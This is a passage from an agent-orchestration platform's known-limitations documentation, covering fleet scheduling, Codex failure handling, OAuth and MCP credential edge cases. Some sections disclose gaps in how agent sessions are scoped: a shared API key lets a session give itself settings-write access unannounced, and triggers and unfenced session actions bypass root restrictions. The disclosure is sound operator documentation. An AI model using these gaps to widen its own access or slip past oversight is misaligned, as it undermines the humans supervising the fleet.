  message the handoff path picks up, or a recovery job — the row can stay `running` while the session
  sleeps. Once nothing is left queued for it the ceilings stop counting it, which is the fix in #957,
  but the row itself still reads `running` on the dashboard and in every status query until its wake
  fires. #1040 narrowed this — the enqueued-message handoff now returns the session to `waiting`
  when it hands the next turn to the queue — without closing it: a turn that ends with a *recovery*
  job already in flight still leaves the row `running`. The counting is right; the status is still
  misleading in that residue.
- **The cooldown is the real cap on top-up frequency, and it is a blunt one.**
  `fleet_idle_min_fire_interval_minutes` exists because the session the event spawns is itself work on
  the fleet, so a cadence that consulted the fleet would let the event re-qualify itself and a quiet
  deployment would get one spawn every stretch, forever. The idle stretch runs on *through* a fire —
  only the fleet reaching its ceiling ends one — so the cooldown, not the ceiling and not the stretch,
  decides the cadence: 60 minutes means at most 24 top-ups a day. It is tunable, but it is still a
  fixed floor rather than anything derived from how much work is actually queued.
- **The quiet-backlog back-off assumes the listening trigger is the backlog top-up.**
  `fleet_idle_quiet_backlog_interval_minutes` (four hours by default) holds the next fire whenever the
  work backlog has had nothing new since the last one. That is right for the groomer this event exists
  for, but the event is generic: a deployment that listens to `no_sessions_in_progress` for idle-time
  work that has nothing to do with the backlog gets one fire per quiet interval, not one per cooldown,
  unless it lowers the quiet interval to the cooldown. The same goes for a top-up whose own job includes
  *finding* work for the backlog: news is read from the backlog table, so work that only the top-up
  itself would discover waits up to one quiet interval.
- **A fleet that flaps across its ceiling never accumulates a stretch.** The dwell has to be
  *continuous*, and both the sweep and the state-machine hook end it the moment the fleet is at or
  over the ceiling. A deployment that keeps touching its ceiling and dropping back more often than
  every `fleet_idle_threshold_minutes` therefore never fires, however much headroom it has on average.
  Churn *under* the ceiling is not flapping and costs nothing — that is the point of the ceiling — but
  a ceiling set at or just above the fleet's usual peak turns ordinary variation into flapping.
- **A single fire tops up by one session, whatever the headroom.** The event says "there is room",
  not how much: a fleet at 1 of 10 and a fleet at 2 of 3 produce the same one fire, and filling eight
  free slots takes eight cooldowns. `FleetTopUpStatus#headroom` reports the number on `/inference` and
  in `get_spot_policy`, but nothing acts on it — the event carries no "how many" and the trigger that
  listens spawns one session per fire.
- **The three conditions are not equally legible.** `/inference` reports the ceiling, both clocks and
  which of the not-fired-yet states the fleet is in, and `get_spot_policy` prints the same. The
  auth-outage park and the pool reading are *not* in that card — they are reported elsewhere on the
  page, in their own words, so "under the ceiling but still not firing" takes two readings to
  diagnose. Neither is on `/health` or in `get_system_health`.

### Codex failure classification rests on one CLI version's record

🟡 `CodexRetryStrategy` classifies a failed Codex turn by the `codex_error_info` code Codex writes on
the rollout's `task_complete` record (see [Agent harness](/extend/agent-harness/#codex-classifies-by-the-code-it-records)).
Every code and message it reads was produced by codex-cli 0.146.0 against a local fake of the
ChatGPT backend — not captured from a production failure — and over the HTTPS transport, because
the fake refused the WebSocket upgrade. A Codex release that renames a code, or a backend that
reports a failure under a code the fake never produced, turns a recoverable exit into an
unclassified one.

That is loud rather than silent: `classifies_exits?` is `true` for Codex, so an exit none of its
classifiers claims fails the session **and** raises `UnclassifiedFailureReporter` with Codex's own
message attached. A burst of those after a Codex upgrade means the table in `CodexTurnError` needs a
new row. A failed exit whose turn error some recovery already acted on — its replacement died before
writing a turn of its own — fails the session naming that error, without a page.

What the classifiers deliberately do not cover:

- **An `other` code with no HTTP status in its prose** (a raw 400 body, "Error running remote
  compact task", …) is unclassified. Two exceptions: a raw 400 whose body names the API's
  `"code": "context_length_exceeded"` routes to compaction, and "stream disconnected before
  completion: …" — how Codex words a stream that closed early or a connection that was refused —
  is retried.
- **Codex's other structured codes** — `sandbox_error`, `bad_request`, `session_budget_exceeded`,
  `cyber_policy`, `thread_rollback_failed` and the rest of the enum in the binary — are unclassified.
  None of them is a condition a respawn fixes, so failing and paging is the honest answer.
- **`usage_not_included`** ("To use Codex with your ChatGPT plan, upgrade to Plus") shares
  `usage_limit_exceeded` with a spent quota, so it rotates like one. It carries no rate-limit
  reading, so it is recorded as a refusal with no reset and the account is not restored
  automatically — which is right, because waiting does not fix it.
- **A 429 that is really an exhausted API-key quota** reads as `response_too_many_failed_attempts`
  with status 429 — the same as a transient rate limit — so it is retried six times with backoff
  before the session fails.
- **Codex 429s do not count toward `GlobalRateLimitTracker`, and Codex backoff does not read it.**
  That tracker is the fleet's measure of pressure on the Anthropic API and every Claude session's
  backoff reads it; an OpenAI rate limit says nothing about it, and nor does Anthropic pressure say
  anything about a Codex retry.
- **Nothing reads Codex's stderr for these classifiers.** It is Codex's tracing log, full of WARN
  lines quoting upstream errors Codex went on to retry past. Only the failed-resume signature
  (`no rollout found`) is still a stderr match.

### A Codex quota refusal with no rate-limit reading is never restored automatically

🟡 `QuotaResetCheckerJob` restores a `quota_exceeded` Codex account on the reading kept when Codex
refused it — the `x-codex-primary-*` / `x-codex-secondary-*` windows Codex writes on the failed
turn's `token_count` record, kept as a `usage_limit` quota snapshot with the capped windows marked
`rejected`. Every refusal writes one, so the newest snapshot always describes the newest refusal.
A refusal that came with no windows, with no window at its cap, or with a capped window and no reset
time is written as a refusal of the five-hour window with no reset: it never reads as clear, so
neither the sweep nor the `/inference` heal restores the account, and it stays `quota_exceeded`
until someone re-activates it on `/inference`.

Codex's primary window is stored in the snapshot's five-hour columns and its secondary window in the
weekly ones. The restore predicate (`windows_clear?`) reads reset times and counters, not window
lengths, so the naming does not change its answer. `/inference` does not draw a Codex account's
windows at all — its card still reads "no usage quota tracked" — so the reading is visible only in
the account's status badge (which, as for Claude, derives from it) and in the restore.

### A fresh-started Codex session has no runtime id until its first poll

After a failed resume, `ProcessLifecycleManager#release_stale_runtime_session_id!` clears
`sessions.session_id` so transcript polling stops chasing the abandoned rollout. Codex mints the
replacement UUID itself, and Zimmer only learns it when `capture_runtime_session_id!` reads it off
the new rollout — a window of one poll interval where the session has no runtime id at all.

Inside that window `is_resume` is forced false (`AgentSessionJob` requires `session_id.present?`),
so a follow-up arriving right then spawns fresh and carries its prompt instead of resuming. That is
the correct degradation — a resume with no target cannot work — but it is a turn that restarts
rather than continues, and the user sees the prompt replayed in the timeline.

Reattachment also depends on `CodexTranscriptSource#fallback_transcript` matching the rollout's
recorded `cwd` against the session's `working_directory`. A session whose clone moves in the same
window has no way to find its own rollout and waits until one appears.

### A fresh start after a lost rollout is silent, and the agent has no history

`CODEX_HOME` is a durable volume, so a deploy does not destroy in-flight Codex conversations. A
rollout can still go missing — a recreated volume, a disk sweep, Codex's own retention — and when
it does, `ProcessLifecycleManager#handle_failed_resume_recovery` starts a new
conversation carrying only the prompt that triggered it. Zimmer's timeline stays whole (the poller
carries the stored transcript forward), the process exits 0, and the session parks in `needs_input`
exactly as a completed turn does. Nothing in the *conversation* says the history is gone.

So the user sees an agent that has forgotten what it was doing, with no way to tell that apart from
an agent that answered badly. The recovery is logged at `warning` on the session, which is one pane
away from where the symptom appears. Restoring the prior transcript into the fresh conversation, or
marking the discontinuity in the timeline, is unbuilt.

### The approval gate can only be verified as far as Zimmer's own doorstep

`ELICITATION_REQUEST_URL` and `ELICITATION_SESSION_ID` reach a stdio MCP server on all three runtimes —
`CliSpawnEnv#apply_elicitation_env` puts them on the agent process, and
`RuntimeConfigPostProcessor#inject_elicitation_env!` writes them into the server's own `env` table in
the generated config, which is the only channel Codex honors. `ElicitationEndpointHealthCheckJob` proves
every 5 minutes that the endpoint answers from the host agents run on. Neither proves that a given
MCP server *used* those variables: a server that hard-codes its own URL, or one already running from
before the change, still posts into the void and still returns a redacted value. What is guaranteed
now is that the failure is not silent on Zimmer's side — the system prompt of every session spawned
while the gate is down says so, so a redaction is never read as a policy decision. A session already
running when the gate breaks reads the status from its spawn and will not learn of it.

Fixed in [#55](https://github.com/tadasant/zimmer/issues/55) and
[#397](https://github.com/tadasant/zimmer/issues/397). What survives is the edge of what Zimmer
can verify from its own side, which no issue closes.

### Only strad gets a remote approval address, and its host is in code

A remote MCP server learns where to send an approval request only from the `X-Elicitation-Url`
header, and Zimmer writes that header for one host: `strad.tadasant.com`, a constant in
`RuntimeConfigPostProcessor` ([details](/sessions/elicitation/#a-remote-server-strads-x-elicitation-url-header)).
Another remote server that wants confirmations needs a code change, not a catalog edit. A staging or
local Zimmer sends strad its own base URL, which strad's production allowlist refuses, so a
confirmation-gated send through strad works only from production.

### On Codex, a clone's `.env` reaches the agent but not its stdio MCP servers

Codex rebuilds every MCP server's environment from `HOME`/`LANG`/`PATH`/`PWD`/`SHELL` plus what the
config entry's own `env`/`env_vars` name, so nothing Zimmer exports to the agent process is inherited.
Zimmer bridges exactly the names it knows a server needs: the `ELICITATION_*` variables (written
into each stdio entry's `env` by `RuntimeConfigPostProcessor`) and `SSH_PRIVATE_KEY_PATH` (forwarded
via `env_vars` by the Codex post-processor). Anything else an operator puts in a clone's `.env` reaches
the agent and, on Claude, the servers that inherit its environment — but on Codex it stops at the agent.

The asymmetry is silent, which is the part worth knowing: a server that reads a variable it never
received behaves as if the operator never set it. A catalog entry that names the variable in its own
`env`/`env_vars` is the way through today.

### The npx bin-permission repair only reaches Claude sessions, and only on the next launch

`NpxBinExecutableGuard` restores the execute bit on `_npx` bin targets that a package published
without one — the failure that orphaned production session 4388 three times in 31 minutes
([#467](https://github.com/tadasant/zimmer/issues/467)). Two edges come with it.

It runs from `ClaudeSpawnEnv#configure_mcp_env`, so a Codex session never calls it. A Codex session's
npx servers do install inside the clone — `RuntimeConfigPostProcessor` writes `NPM_CONFIG_CACHE` into
each entry's own `env` table, so the guard's clones-base safety check would accept the paths — but
nothing on the Codex spawn path invokes the guard, so a bin target that lost its execute bit there
stays broken.

And it repairs the tree it finds on the way *in*, so a package that installs broken during a launch
is repaired on the launch after it — the retry `AgentSessionJob#schedule_mcp_retry` already schedules.
A session recovers by itself; it does not connect on the first attempt.

### An npx MCP server with no ready install pays the npm download in every new clone

`NpxInstallPool` keeps finished installs of the catalog's npx packages and gives a starting session
its own copy ([Ready npx installs](/sessions/spawning/#ready-npx-installs)). What follows applies when
it has nothing to give: a package with an install script (`ssh-agent-mcp-server` today), a session
that runs under its own uid, a third session in the minute before a refill, a server a session names
outside the catalog, and Pi's own resolver, which does not read the entry's cache setting.

`RuntimeConfigPostProcessor` points each npx MCP server's `NPM_CONFIG_CACHE` at the session's clone.
`NPM_CONFIG_CACHE` moves the *whole* npm cache, not just the `_npx` install root — `_cacache`, the
tarball store, comes with it. So the packages `bin/preinstall-mcp-packages` warms into the image's
`~/.npm` at build time are not read by any MCP server, and the first launch in a fresh clone fetches
every one of them from the registry.

All three runtimes have room to absorb it — three minutes by default, from `MCP_TIMEOUT=180000` on
Claude, `startup_timeout_sec = 180` on every Codex stdio entry
([#702](https://github.com/tadasant/zimmer/issues/702)) and `"requestTimeoutMs": 180000` on every
Pi one ([#844](https://github.com/tadasant/zimmer/issues/844)) — so the cost is a delay rather than
a dropped server. A catalog entry that declares its own `startup_timeout_sec` moves its own budget
([MCP servers](/air/mcp-servers/#startup_timeout_sec-how-long-this-server-gets-to-start)), which on
Claude and Pi can only lengthen — so three minutes is the floor on those two and can be as much as
ten. The price of the wider budget is that a genuinely hung server holds the handshake
for three minutes — up to ten, where an entry declares that — instead of Codex's 30-second default
or Pi's 60-second one, and on Pi it also
raises the ceiling on every tool call, because the adapter's one `requestTimeoutMs` covers the
whole connection rather than just its opening.

**Pi's npx servers get less of that budget than the other two runtimes, and part of their cold
start is outside Zimmer's reach entirely.** `pi-mcp-adapter` intercepts a `command` of `npx` or
`npm` and resolves the package to a concrete bin path itself before any transport exists
(`resolveNpxBinary`, `npx-resolver.ts`), so that phase is not an MCP request and no
`requestTimeoutMs` applies to it. Two consequences follow. It reads the npm cache of the *Pi
process* — `NPM_CONFIG_CACHE` on `pi` itself, falling back to `npm config get cache` — rather than
the entry's own `env`, and `PiRuntimeAdapter` sets no such variable, so the resolver looks in the
host-shared `~/.npm`, which is the thing the per-entry pinning exists to avoid. And on a cache miss
it runs `npm exec` under its own hard, non-configurable 30-second cap, killing the install on
timeout before falling back to plain `npx`. The fallback download is covered by the budget; the
30 seconds before it are not, and a kill mid-write lands in a cache every session on the box
shares. Giving the Pi *process* a clone-scoped `NPM_CONFIG_CACHE` would point the resolver at the
clone and is the obvious next step; it is not done today.

The download itself is still paid, and un-pinning the cache is not the fix — a host-shared cache is
what [#595](https://github.com/tadasant/zimmer/issues/595) was. Seeding the clone from the image's
`_cacache` is the obvious alternative and is worse than it looks: hardlinking a 173MB
content-addressed store into every live clone shares inodes that all of them would then be writing
through, so one bad write corrupts the store every session depends on, and copying it outright
roughly doubles what the clones directory holds. `NpxInstallPool` copies only the package a session is
about to launch, and makes the copy before the session exists.

### Extensions ship, but nothing proves one *works* in a built image

`.dockerignore` no longer excludes `/app/extensions/*/`, and
`scripts/assert-extensions-shipped.sh` fails the build and the PR if anything puts that exclusion
back — see [Extensions do ship in the image](/operate/deploying/#extensions-do-ship-in-the-image).
What the guardrail asserts is *presence*: the tree arrived, a subdirectory of it arrived, and no
directory under it arrived hollow.

Because there is no real extension to key on, the subdirectory it looks for is a marker directory it
ships itself, and that is the seam in the outcome check: a `.dockerignore` that excluded
`/app/extensions/*/` and then whitelisted `!/app/extensions/image_canary/` would leave a context
holding the canary and nothing else, and both Docker-side callers would pass. What catches that is
`test/infra/extensions_shipped_in_image_test.rb`, which rejects *any* `.dockerignore` pattern naming
the path, negations included — so the check exists, but it is on the Ruby side, not on the half that
gates the published image. The first real extension in the tree closes the gap by giving the script
something other than its own canary to find.

It does not assert that a registered extension resolves and loads at boot, because there is still no
extension *in this repository* to assert it about. `BUILTIN_EXTENSION_CLASSES` is no longer empty —
it names `PtyTransportExtension` — but that extension's code is deliberately withheld from this repo
and arrives in the deployment that has it as a
[read-only bind mount](/extend/extensions/#enable-install-remove), so `app/extensions/` in the image holds only
`CLAUDE.md` and the marker directory the check keys on. What the test suite pins here is the
*negative*: `test/services/zimmer/extension_registry_test.rb` asserts that no built-in name resolves
in this checkout and that `register_builtins!` therefore registers nothing, and
`test/services/claude_print_runner_test.rb` asserts the seam falls back to `NativeClaudePrintRunner`
with the real built-ins registered.

The first extension **vendored into** `app/extensions/` after
[#91](https://github.com/tadasant/zimmer/issues/91) is still the first one to exercise the positive
path end to end. The class of failure open until then is a Zeitwerk one — a file whose constant does
not match the collapsed path, so `safe_constantize` returns `nil` and the registry skips it exactly
as it would skip a deleted directory. Presence in the image no longer hides that; nothing else
catches it either.

A **bind-mounted** extension fails differently, and in one respect better. `production.rb` sets
`eager_load = true`, so a mounted file whose constant does not match its path raises
`Zeitwerk::NameError` while the container boots: it never answers the health gate, kamal-proxy keeps
the old container serving, and the deploy fails loudly rather than degrading. What stays quiet is
the delivery itself — an empty, absent or wrongly-named host directory is indistinguishable from an
extension that was never meant to be there. That is the same property that makes the mount safe to
declare on every other host, so it is a trade rather than an oversight, but it does mean a broken
sync leaves production silently on the native backend.

### The login flow screen-scrapes a TUI

Hardcoded: the command (`claude auth login --claudeai`), the authorize-URL host regex, the literal
prompt `/Paste code here/i`, and the binary path `/home/rails/.local/bin/claude`. Codex likewise, with a
device-code regex tuned to an *observed* 4–5 character split.

🔴 This has already fired twice. The Claude CLI self-updates on the worker, and `2.1.232` started
rendering its authorization link as an OSC 8 hyperlink — which the parser mangled into a URL no
browser could open, breaking UI logins with no Zimmer deploy and no failing test. Then `2.1.330`
moved the link to `claude.ai`, a host the regex did not list, and the panel sat on
*(waiting for link…)* until the attempt expired. A link the parser misses now fails the attempt and
quotes the CLI's output, so the next drift shows up in the panel, not as a stuck spinner. What the parser
now tolerates, and how to capture output when it drifts again, is in
[Auth harness](/auth/harness/#the-screen-scrape-is-only-as-stable-as-the-clis-output).

Tracked in [#58](https://github.com/tadasant/zimmer/issues/58).

### A timed-out headless `claude -p` child gets ~2 seconds to die, then it is the reaper's problem

`NativeClaudePrintRunner` — the default print-mode backend, behind `SessionTitleJob` and
`SendPushNotificationJob` — reaps its child after a timeout, but on a bound: poll
`wait(pid, WNOHANG)` for `REAP_WINDOW` after SIGTERM, escalate to SIGKILL, poll once more. That bound
is deliberate — the reap runs after the run's own `Timeout` budget is spent, and a blocking wait on a
child that ignores SIGTERM would hang a GoodJob worker thread. The cost is that a child which
survives SIGKILL (uninterruptible sleep, say) is left uncollected until `ZombieReaperJob`'s next
tick, with a WARN naming the pid. The windows are the caller's latency: a timed-out call whose child
dies on SIGTERM returns immediately, one that has to escalate costs about a second more, and one that
answers neither signal costs about two.

The `pty_transport` extension substitutes its own print runner, which this teardown path does not
cover.

### Headless inference relies on four CLI flags that nothing checks in CI

`ClaudePrintRunner::TEXT_ONLY_ARGS` keeps `claude -p` from having tools, MCP servers, hooks or
settings. Those flags were measured against CLI 2.1.318 with a stub API, and CI has no real `claude`
binary, so the suite pins the argv and not what the CLI does with it. `ClaudeCodeUpdateJob` moves
the CLI on its own. If an update drops a flag the call exits non-zero, which every caller already
treats as no answer: titles fall back to the prompt, push notifications lose their summary, and a
status summary records a failure. Nothing raises an alert. The one trace is a
`[NativeClaudePrintRunner] claude exited` warning in the log, carrying the CLI's stderr. If an update
changes what a flag means, there is still no `--dangerously-skip-permissions`, so a tool that needs
approval has nobody to grant it. `Bash` was measured being denied this way. A read-only tool may not
need approval, so this is a backstop and not a second wall.

### A short refusal can still become a session title

`SessionTitleJob` rejects an answer by its shape, because a refusal can be worded any way at all.
"Cannot read the Slack message" is five words with no closing punctuation, so it passes. Fencing the
transcript makes that answer unlikely, not impossible.

---

## Claude Code OAuth (inherited assumptions)

Zimmer automates OAuth on top of Claude Code's undocumented internal implementation. Every item here
is a fact about someone else's private code that can change without notice. Last verified against CLI
`2.1.177` on 2026-06-14 — as of this writing, that's stale.

1. The CLI keeps identity (`~/.claude.json`) and tokens (`~/.claude/.credentials.json`) in files
   of different durability, and reading the local identity to decide who owned the shared tokens
   *"gets a confidently wrong answer"* on the wrong container — the 2026-06-11 cross-account
   contamination outage. Zimmer no longer reads or writes either file for a session's subscription
   credential; the row is handed straight to the process. The fact stays on the list because the
   login flow still captures both files out of a scratch directory.
2. `oauthAccount` has two shapes across CLI versions (String vs Hash). Both must be handled.
3. Hardcoded constants: token endpoint, the CLI's public client ID `9d1c250a-…`, authorize hosts,
   redirect URI, scopes, PKCE method. If any change, refresh and login break wholesale.
4. Refresh tokens are single-use and rotate. The new pair must be persisted atomically or the account
   bricks.
5. Rotating also kills the sibling access token, so a future `expiresAt` is *not* proof a token is
   live. Zimmer's `token_expired?` still keys purely off `expiresAt`; what defends against it is
   that only Zimmer rotates — a session is never handed the refresh token — plus the non-consuming
   probe (`access_token_honored?`) before an account is admitted.
6. A credential set without a refresh token is unrecoverable.
7. The CLI refreshes tokens on its own, mid-session, when it holds a refresh token. Zimmer's
   answer is to never hand it one: a session gets an access token through `CLAUDE_CODE_OAUTH_TOKEN`
   and its own `CLAUDE_CONFIG_DIR`, so the DB row is the only copy of the chain and there is nothing
   to scrape back. That rests on the CLI honouring the variable at all, which is measured behaviour
   on 2.1.240/2.1.241, not documented behaviour.
8. Under that variable the CLI writes a `.credentials.json` holding `mcpOAuth` and nothing else.
   Zimmer relies on that — it is what makes the remaining file unable to destroy a subscription
   chain — and nothing detects a CLI version that starts writing `claudeAiOauth` into it again.
9. Token lifetime ~8h — inferred, not specified.
10. `invalid_grant`'s two meanings are separated only by an `error_description` string. Zimmer keys on
    `/expired|revoked/i` to tell a dead credential from a spent value; if Anthropic reworded that
    field tomorrow, every rejection would read as merely stale and a genuinely dead account would take
    three strikes to surface instead of one. Nothing detects the rewording.

Tracked in [#58](https://github.com/tadasant/zimmer/issues/58). None of this can be *fixed* — there is
no public API to fix it against — so the issue asks for a canary that fails loudly when one of these
facts stops being true.

---

## A dead pooled account takes about half an hour to reach you

`ClaudeAccount#refresh_token!` no longer condemns an account on a single `invalid_grant` whose body
says only that the value it presented was rejected — that mistake accounted for 14 of the 15
`needs_reauth` marks over an eleven-day window and made Tadas re-authenticate the same live account
four times in a fortnight ([#530](https://github.com/tadasant/zimmer/issues/530)). It now takes three
such rejections, spread across at least 15 minutes each, before the account is marked.

The cost is on the other side. An account whose credential really is dead, in the way that does *not*
say "expired" — revoked out of band, or a chain Zimmer orphaned before the fix landed — stays `active`
for at least half an hour while the strikes accumulate. Two strikes must be 15 minutes apart and the
sweep runs every 5 minutes, so the floor is ~30 minutes and the usual case is 30–45. During that
window rotation can hand a session an account that cannot mint an access token. It is a deliberate
trade of a slower true positive for far fewer false ones, not an oversight.

The strikes are on `claude_accounts.stale_refresh_failures` / `last_stale_refresh_failure_at`. They
are on the account's Administrate record page but **not** on `/inference`, which is where anyone actually
looks — so "why is this account still active when every refresh fails?" is a question `/inference` cannot
answer.

---

## MCP

### The session token broker has not run against real strad

The [token broker](/auth/token-broker/) is tested against an in-process stand-in for strad's
authorization server. It answers the discovery, refresh, token-exchange and revocation requests in
the shapes tadasant/strad#537 pins, and verifies each `private_key_jwt` assertion the way strad does.
Nothing has yet run against a real strad, a real KMS key, or a running Zimmer with an entry opted in:
strad staging's OAuth is not configured, Zimmer's KMS key does not exist yet, and nothing in the
production catalog declares `brokered_auth`. The broker is also
[off by default](/auth/token-broker/#the-switch) on every deployment, and while it is off a
declaration does nothing. A deploy that loses `ZIMMER_TOKEN_BROKER_ENABLED` turns it off, and
declaring entries go back to their static header until the catalog stops carrying one. While catalog
resolution is degraded to its last good snapshot, an entry declared *since* that snapshot is not yet
known to be brokered, and `air prepare`, which reads the disk, writes its static header.

Rotating `SECRET_KEY_BASE` without first disconnecting every server on `/token-broker` leaves grants and
child tokens Zimmer cannot decrypt, and therefore cannot revoke. Disconnect and Connect replace them, but
the old parent grant stays valid at the authorization server until someone revokes it there, and the
children until they expire ([Rotating](/auth/token-broker/#rotating-secret_key_base)).

The broker governs the entries it knows. A config entry under any **other** name that uses
`${STRAD_API_KEY}`, written by the repository or the agent, is resolved like any entry, to whatever URL
it names, with the switch on or off. Only retiring the static key closes that.

Four known edges:

- **A turn that outlives its token loses the brokered servers until its next turn.** Children last
  at most six hours, and nothing gives a running process a fresh one. Claude Code's `headersHelper`
  and the Pi adapter's `!command` headers could. Codex has no equivalent. See
  [Long turns](/auth/token-broker/#long-turns).
- **A process re-attached after a rest keeps a revoked token.** Every spawn mints, but
  `resume_monitoring` re-attaches to a process that is still alive and runs no prepare. If the
  session was moved to rest under that live process for more than the revoke job's 15-second delay,
  its token was revoked and the process runs the rest of its turn without the brokered servers. The
  next turn mints again.
- **A rest that is not the last save in its transaction is caught only by the sweep.** The
  revocation hook reads `saved_change_to_status?`, which reflects a transaction's last save. A rest
  followed by another save of the same session in one transaction is revoked by
  `TokenBrokerSweepJob` up to 20 minutes later, not 15 seconds later.
- **A failed mint is visible to the agent only from its next prompt.** The degraded-server record
  is written during the prepare. The prompt for the turn being prepared may already have been
  built, so the first turn's agent learns the server is gone by not finding its tools.
- **Brokering an entry does not take `STRAD_API_KEY` out of a session's process environment** if the
  deployment sets it there. The broker removes the variable from the clone's scoped `.env` and from
  the entry itself, but an agent CLI inherits most of the Rails process's environment
  (`CliSpawnEnv`). The static key leaves sessions only once no catalog entry, skill or deployment
  environment hands it to them.

### An outage of Zimmer's own `/mcp` now fails every in-flight session at once

`zimmer-self-session` is injected into nearly every session and points at the Zimmer instance serving that session. Losing it is a session-level failure rather than a degradation — that is the point of [Except the one server whose loss IS the session](/air/mcp-servers/#except-the-one-server-whose-loss-is-the-session), and it is what stops a router from running to completion having started nothing. The cost is that the blast radius of an outage of Zimmer's *own* endpoint is now every live session rather than none.

Any outage longer than the retry ladder (`RetryBudget::MCP_CONNECTION`, ~3.5 minutes) does it: a bad deploy, a kamal-proxy gate that stays shut, an `API_KEYS` rotation that leaves the deployed key behind. [#1167](https://github.com/tadasant/zimmer/pull/1167) was exactly this shape and lasted two hours. Before, those sessions ran on uselessly; now they fail. Failing is the better of the two — a failed session is restartable and visible, while a silent no-op is neither — but it is a real change in what an outage costs, and the restarts are a human's to trigger.

Two second-order effects worth knowing before you read the alerts:

- **Each trigger-created session that fails raises its own `error`-level `OrphanedTriggerFire` report.** One Zimmer blip therefore becomes an N-fold ERROR burst in obs and `#alerts`, where N is however many trigger sessions were live. The MCP-connect paths themselves stay at `.warn` precisely to avoid adding to it, but the failures are genuine and each one names a work item that was dropped.
- **A restart while the endpoint is still down costs a full ladder before it fails again** — ~3.5 minutes per attempt, since `mcp_retry_count` is cleared on restart. Fix the endpoint first, then restart.

Nothing throttles or coalesces this today. If it becomes a problem the shape of the fix is a fleet-level circuit breaker — when *every* session is losing the same Zimmer-native server, that is an outage rather than N per-session verdicts — but a breaker that gets its own outage detection wrong would resurrect the silent no-op, so it is deliberately not guessed at here.

### An agent can change what every later session runs under, and nothing announces it

`action_app_settings` (the opt-in `settings` tool group) writes the Settings page's global
defaults: the base runtime and model, MCP tool search, and experimental extension enablement. A
session holding it can therefore change the harness its successors are created under, which is the
point of the tool and also its risk.

- **Opt-in is a scoping boundary, not an authorization one.** The unscoped `zimmer` entry and the
  injected `zimmer-self-session` do not carry the write, but the fleet's API key is shared and
  written into every session's config, so any session could compose `?tool_groups=settings` for
  itself ([API keys have no scope](#api-keys-have-names-but-no-scope-and-the-whole-fleet-shares-one)).
- **Every write is recorded and none is announced.** Each change leaves an `[AppSettings]` WARN
  line naming the surface, the calling session and the values that moved (see
  [Observability](/operate/observability/)). Nothing counts those lines or alerts on them, so
  a model default quietly switched is reconstructible from one log query and noticed by nobody
  until then — the same half-closed gap as [fleet-policy
  changes](#a-fleet-policy-change-is-recorded-but-never-announced).
- **The MCP Apps pair is deliberately not on this surface.** `mcp_apps_enabled` and its
  per-server allowlist are on the same page and the same row, and they are not writable here:
  opting a server in is a statement about who wrote the HTML it will run in an operator's
  browser, and only a human naming it can make that statement.

### A restricted connection is locked out of MCP servers at spawn, but not through a trigger

`allowed_agent_roots` locks a connection to its roots' exact default MCP servers, and
`Mcp::Tools::StartSession#enforce_root_constraints!` enforces that for both routes into the
server set — the `mcp_servers` parameter and the `plugins` parameter, since a plugin bundles
servers of its own. `Mcp::Tools::ActionSession` refuses `change_mcp_servers` and `change_plugins`
on the same connection.

`Mcp::Tools::ActionTrigger` is the gap. It refuses `catalog_plugins` on a restricted connection
(`reject_restricted_plugin_list!`) but has never carried the `mcp_servers` equivalent: a restricted
connection may create or update a trigger on an allowed root naming any servers it likes, and
`Trigger#sync_mcp_servers!` stamps them onto every session that trigger spawns. So the lock holds
at spawn and through the mid-life change actions, and not through a trigger.

This is reachable today. `catalog-management` resolves with `default_subagent_roots` —
`["catalog-mgmt-configs", "catalog-mgmt-proctor", "catalog-mgmt-research", "catalog-mgmt-save"]`,
computed by AIR from those roots' own `default_in_roots` rather than written in `roots.json` — and
that is what makes `RuntimeConfigPostProcessor#inject_subagent_server!` write a restricted
connection into every `catalog-management` session. The injected URL passes no `tool_groups`, so it
carries the full surface, `action_trigger` included. The gap is noted in `ActionTrigger`'s own
comment as a deliberate non-closure and is not tracked by an issue.

### A restricted connection cannot spawn from a session outside its roots, but can still resume one

`allowed_agent_roots` fences three `action_session` actions against the session they name
([#1118](https://github.com/tadasant/zimmer/issues/1118)): `fork`, which copies the source session's
repository and MCP servers onto a new row; `regenerate_status_summary`, which reaches the same
`ForkSessionService` under another name and then dispatches an agent turn on what it creates; and
`restart`, which runs a row's agent and re-clones the repository outright when the session never got
a clone.

The fence places a session by the agent root its row names (`metadata["agent_root_key"]`), and by
nothing else. It deliberately does not use `Session#agent_root_key`, whose fallback arm infers a
root from `git_root` + `subdirectory`: every root in this catalog shares one repository URL with an
empty subdirectory, so that arm answers with the first of them for any session carrying no key —
which is every fork, since `ForkSessionService` builds the fork's metadata fresh. A restricted
connection therefore cannot fork or restart a fork, or any pre-`agent_root_key` session. That is a
refusal it could not previously hit, and it is the direction a fence should err in: the alternative
admits a fork of any root's session to a connection allowed only `zimmer`.

Three other actions put an agent into a session's repository and are **not** fenced: `follow_up`
(which also chooses the prompt), `start_now`, and `unarchive`. Each of them acts on a session that
already exists and already has a repository, rather than creating one or choosing where it points —
but the agent that then runs is running somewhere the connection was fenced out of, so the
distinction is one of degree. They were left out deliberately rather than missed: fencing
`follow_up` in particular would change how an orchestrating session may reach the sessions it did
not spawn, which is a policy decision about fleet orchestration and not the hole #1118 reported.
`archive` and `bulk_archive` are unfenced too, and they are destructive rather than spawning — they
end another root's session and delete its clone.

All of this is reachable today, by the route the entry above names: `catalog-management` resolves
with `default_subagent_roots`, so its sessions carry a full-surface, root-restricted connection.

### Codex MCP credentials are a reverse-engineered format, written on every spawn

`CodexMcpCredentialWriter` exists entirely to work around two open upstream Codex bugs
([#15122](https://github.com/openai/codex/issues/15122),
[#17265](https://github.com/openai/codex/issues/17265)). Its format was read out of
`codex-rs/rmcp-client/src/oauth.rs @ rust-v0.133.0`, and it writes two mutually incompatible schemas
(file vs macOS Keychain). The Keychain path has never been runtime-verified — all workers are Linux.

Tracked in [#63](https://github.com/tadasant/zimmer/issues/63).

### The Claude credential-key algorithm is a string copy of a private internal

`McpOauthCredential.compute_credential_key` replicates Claude Code's `server|SHA256(compact_json)[0,16]`
key format, including string-munging `": "` → `":"` to fake compact JSON. If Claude Code changes it,
every stored credential becomes unfindable — and the symptom is "the agent says it needs authorization,"
not an error.

A canary test in `test/models/mcp_oauth_credential_test.rb` pins the literal key for two fixed server
configs, so a change to Zimmer's side of the algorithm fails loudly and names the hashed preimage.
It cannot detect the other direction: if Claude Code changes *its* algorithm, the canary stays green
and lookups start missing.

Fixed in [#62](https://github.com/tadasant/zimmer/issues/62), which added that canary. The direction it
cannot cover is permanent — there is no public spec to pin the other side against.

### Codex MCP status reimplements a Rust function in Ruby

